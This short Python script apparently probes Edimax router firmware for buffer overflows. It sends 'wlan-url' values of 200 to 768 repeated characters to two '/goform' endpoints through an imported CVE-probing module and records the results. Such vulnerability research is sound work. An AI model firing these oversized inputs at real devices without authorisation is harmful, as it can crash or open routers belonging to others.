import sys
sys.path.insert(0, '/tmp')
import edimax_known_cve_probe2 as p
p.OUT = '/tmp/edimax-newcandidate-boundary.json'
cases = []
for fn in ('formiNICWpsEnable','formAPModeSwitch'):
    for n in (200, 256, 300, 350, 400, 448, 512, 768):
        cases.append({'name':f'{fn}_wlanurl_{n}','path':f'/goform/{fn}','body':f'wlan-url={"A"*n}','markers':[]})
for fn in ('formiNICWpsEnable','formAPModeSwitch'):
    for rep in (1,2,3):
        cases.append({'name':f'{fn}_wlanurl_512_repeat{rep}','path':f'/goform/{fn}','body':f'wlan-url={"A"*512}','markers':[]})
p.CASES = cases
p.main()
